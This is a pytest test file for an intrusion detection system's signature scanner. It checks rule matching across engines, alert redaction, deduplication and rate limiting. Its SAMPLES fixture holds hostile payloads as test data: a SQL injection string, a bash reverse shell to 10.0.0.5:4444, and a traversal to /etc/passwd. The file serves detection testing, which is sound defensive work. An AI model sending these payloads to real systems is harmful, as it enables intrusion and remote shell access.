"""IDS layer 2: payload signatures with the built-in re engine and, when installed, YARA."""
import json
import sys
import time

import pytest

from discovery import EndpointRegistry
from ids.signature_scanner import (SignatureScanner, load_default_signatures, pick_engine,
                                   signatures_to_yara)
from models import PacketEvent
from snapshot import SnapshotBuilder


def eicar() -> bytes:
    """Joined at run time from the split hex parts, never stored whole (antivirus deletes it)."""
    sig = next(s for s in load_default_signatures() if s["name"] == "eicar_test_file")
    return bytes.fromhex("".join(sig["patterns"][0]["hex_parts"]))


SAMPLES = {
    "sql_injection": b"GET /?id=1%27%20OR%201=1-- HTTP/1.1\r\nHost: 192.168.1.29:8000\r\n\r\n",
    "command_injection": b"POST /run HTTP/1.1\r\n\r\ncmd=bash -i >& /dev/tcp/10.0.0.5/4444 0>&1",
    "directory_traversal": b"GET /static/..%2f..%2f..%2fetc/passwd HTTP/1.1\r\n\r\n",
    "scanner_user_agent": b"GET / HTTP/1.1\r\nUser-Agent: sqlmap/1.8 (https://sqlmap.org)\r\n\r\n",
    "http_basic_auth_cleartext": b"GET /admin HTTP/1.1\r\nAuthorization: Basic YWRtaW46c2VjcmV0\r\n\r\n",
}
CLEAN = [
    b"GET /index.html HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
    b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<html><body>Hello, the score was 1 = 1</body></html>",
    b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03com\x00\x00\x01\x00\x01",   # DNS query
]

ENGINES = ["builtin"] + (["yara-x"] if pick_engine("yara-x")[0] == "yara-x" else []) \
    + (["yara"] if pick_engine("yara")[0] == "yara" else [])


def event(payload, src="192.168.1.66", dst="192.168.1.29", ts=1000.0):
    return PacketEvent(ts=ts, src=src, dst=dst, proto="HTTP", length=60 + len(payload or b""),
                       sport=40000, dport=8000, flags="PA", payload=payload)


@pytest.mark.parametrize("engine", ENGINES)
def test_every_default_rule_matches_its_sample(engine, tmp_path):
    scanner = SignatureScanner(rules_dir=str(tmp_path), engine=engine)
    assert scanner.engine == engine
    for rule, payload in SAMPLES.items():
        assert [m["rule"] for m in scanner.scan(payload)] == [rule], rule
    found = scanner.scan(b"some bytes before " + eicar() + b" and after")
    assert [m["rule"] for m in found] == ["eicar_test_file"]


@pytest.mark.parametrize("engine", ENGINES)
def test_normal_traffic_matches_nothing(engine, tmp_path):
    scanner = SignatureScanner(rules_dir=str(tmp_path), engine=engine)
    for payload in CLEAN:
        assert scanner.scan(payload) == []
    assert scanner.scan(b"") == []


def test_yara_conversion_keeps_every_rule():
    text = signatures_to_yara(load_default_signatures())
    assert text.count("rule ") == 6 and "eicar_test_file : malware test" in text
    assert eicar() not in text.encode()           # stored as hex only


def test_falls_back_to_builtin_when_no_yara_is_installed(monkeypatch, tmp_path):
    monkeypatch.setitem(sys.modules, "yara_x", None)     # makes "import yara_x" fail
    monkeypatch.setitem(sys.modules, "yara", None)
    scanner = SignatureScanner(rules_dir=str(tmp_path))
    assert scanner.engine == "builtin"
    assert scanner.capability()["reason"] == "yara-x not installed, yara-python not installed"
    assert scanner.scan(SAMPLES["sql_injection"])[0]["rule"] == "sql_injection"


def test_alert_has_rule_and_addresses_but_never_the_bytes(tmp_path):
    alerts = []
    scanner = SignatureScanner(rules_dir=str(tmp_path), on_alert=lambda a, e: alerts.append(a))
    scanner.process(event(SAMPLES["http_basic_auth_cleartext"]))
    assert len(alerts) == 1
    alert = alerts[0]
    assert alert["rule"] == "http_basic_auth_cleartext" and alert["layer"] == "signature"
    assert (alert["src"], alert["dst"], alert["dport"], alert["proto"]) == ("192.168.1.66", "192.168.1.29",
                                                                           8000, "HTTP")
    text = json.dumps(alert)
    assert "YWRtaW46c2VjcmV0" not in text and "Authorization" not in text


def test_same_attack_again_is_one_alert_per_minute(tmp_path):
    scanner = SignatureScanner(rules_dir=str(tmp_path))
    assert len(scanner.process(event(SAMPLES["sql_injection"], ts=1000))) == 1
    assert scanner.process(event(SAMPLES["sql_injection"], ts=1010)) == []
    assert len(scanner.process(event(SAMPLES["sql_injection"], ts=1061))) == 1
    assert len(scanner.process(event(SAMPLES["sql_injection"], src="192.168.1.70", ts=1062))) == 1


def test_rate_limit_and_full_queue_drop_and_count_without_waiting(tmp_path):
    now = [500.0]
    scanner = SignatureScanner(rules_dir=str(tmp_path), max_per_sec=200, queue_size=50,
                               clock=lambda: now[0])
    start = time.perf_counter()
    accepted = sum(scanner.submit(event(b"GET / HTTP/1.1\r\n\r\n")) for _ in range(300))
    assert time.perf_counter() - start < 1.0                 # the capture thread never waits
    stats = scanner.stats()
    assert accepted == 50 and stats["queued"] == 50
    assert stats["dropped_queue_full"] == 150 and stats["skipped_rate_limit"] == 100
    # a new second: the rate limit starts again, but the queue is still full
    now[0] += 1
    assert scanner.submit(event(b"x")) is False
    assert scanner.stats()["dropped_queue_full"] == 151
    # empty payloads are not scanned and not counted
    assert scanner.submit(event(None)) is False and scanner.submit(event(b"")) is False
    assert scanner.stats()["skipped_rate_limit"] == 100


def test_worker_thread_scans_the_queue(tmp_path):
    alerts = []
    scanner = SignatureScanner(rules_dir=str(tmp_path), on_alert=lambda a, e: alerts.append(a))
    scanner.start()
    try:
        scanner.submit(event(SAMPLES["directory_traversal"]))
        deadline = time.time() + 5
        while not alerts and time.time() < deadline:
            time.sleep(0.02)
    finally:
        scanner.stop()
    assert [a["rule"] for a in alerts] == ["directory_traversal"]
    assert scanner.stats()["scanned"] == 1


@pytest.mark.skipif(pick_engine("auto")[0] == "builtin", reason="needs yara-x or yara-python")
def test_user_rule_files_load_and_broken_ones_are_reported(tmp_path):
    (tmp_path / "good.yar").write_text(
        'rule secret_word { meta: severity = "low" description = "found the secret word" '
        'strings: $a = "netguard-demo-word" condition: $a }')
    (tmp_path / "broken.yara").write_text("rule broken { condition: no_such_thing }")
    (tmp_path / "notes.txt").write_text("not a rule file")
    scanner = SignatureScanner(rules_dir=str(tmp_path))
    cap = scanner.capability()
    assert cap["user_rule_files"] == 1
    assert [e["file"] for e in cap["rule_errors"]] == ["broken.yara"]
    found = scanner.scan(b"...netguard-demo-word...")
    assert found == [{"rule": "secret_word", "severity": "low",
                      "description": "found the secret word", "tags": []}]
    assert scanner.scan(SAMPLES["sql_injection"])[0]["rule"] == "sql_injection"   # defaults still on


def test_builtin_engine_reports_that_yar_files_are_ignored(tmp_path):
    (tmp_path / "good.yar").write_text('rule a { strings: $a = "x" condition: $a }')
    scanner = SignatureScanner(rules_dir=str(tmp_path), engine="builtin")
    errors = scanner.capability()["rule_errors"]
    assert len(errors) == 1 and "need yara" in errors[0]["error"]


def test_payload_never_appears_in_the_snapshot():
    builder = SnapshotBuilder(EndpointRegistry())
    builder.add_packet(event(SAMPLES["http_basic_auth_cleartext"]))
    text = json.dumps(builder.build(1.0, 1.0))
    assert "YWRtaW46c2VjcmV0" not in text and "payload" not in text


def test_scapy_keeps_the_payload_without_padding():
    from scapy.layers.inet import IP, TCP, UDP
    from scapy.layers.l2 import Ether
    from scapy.packet import Padding, Raw
    from capture.scapy_capture import packet_to_event
    ev = packet_to_event(Ether() / IP(src="192.168.1.66", dst="192.168.1.29") /
                         TCP(sport=40000, dport=8000, flags="PA") / Raw(b"GET / HTTP/1.1\r\n\r\n"))
    assert ev.payload == b"GET / HTTP/1.1\r\n\r\n"
    ev = packet_to_event(Ether() / IP() / TCP(flags="A") / Padding(b"\x00" * 6))
    assert ev.payload is None                                # an empty ACK has no payload
    ev = packet_to_event(Ether() / IP() / UDP(dport=53) / Raw(b"x" * 5000))
    assert len(ev.payload) == 4096                           # capped
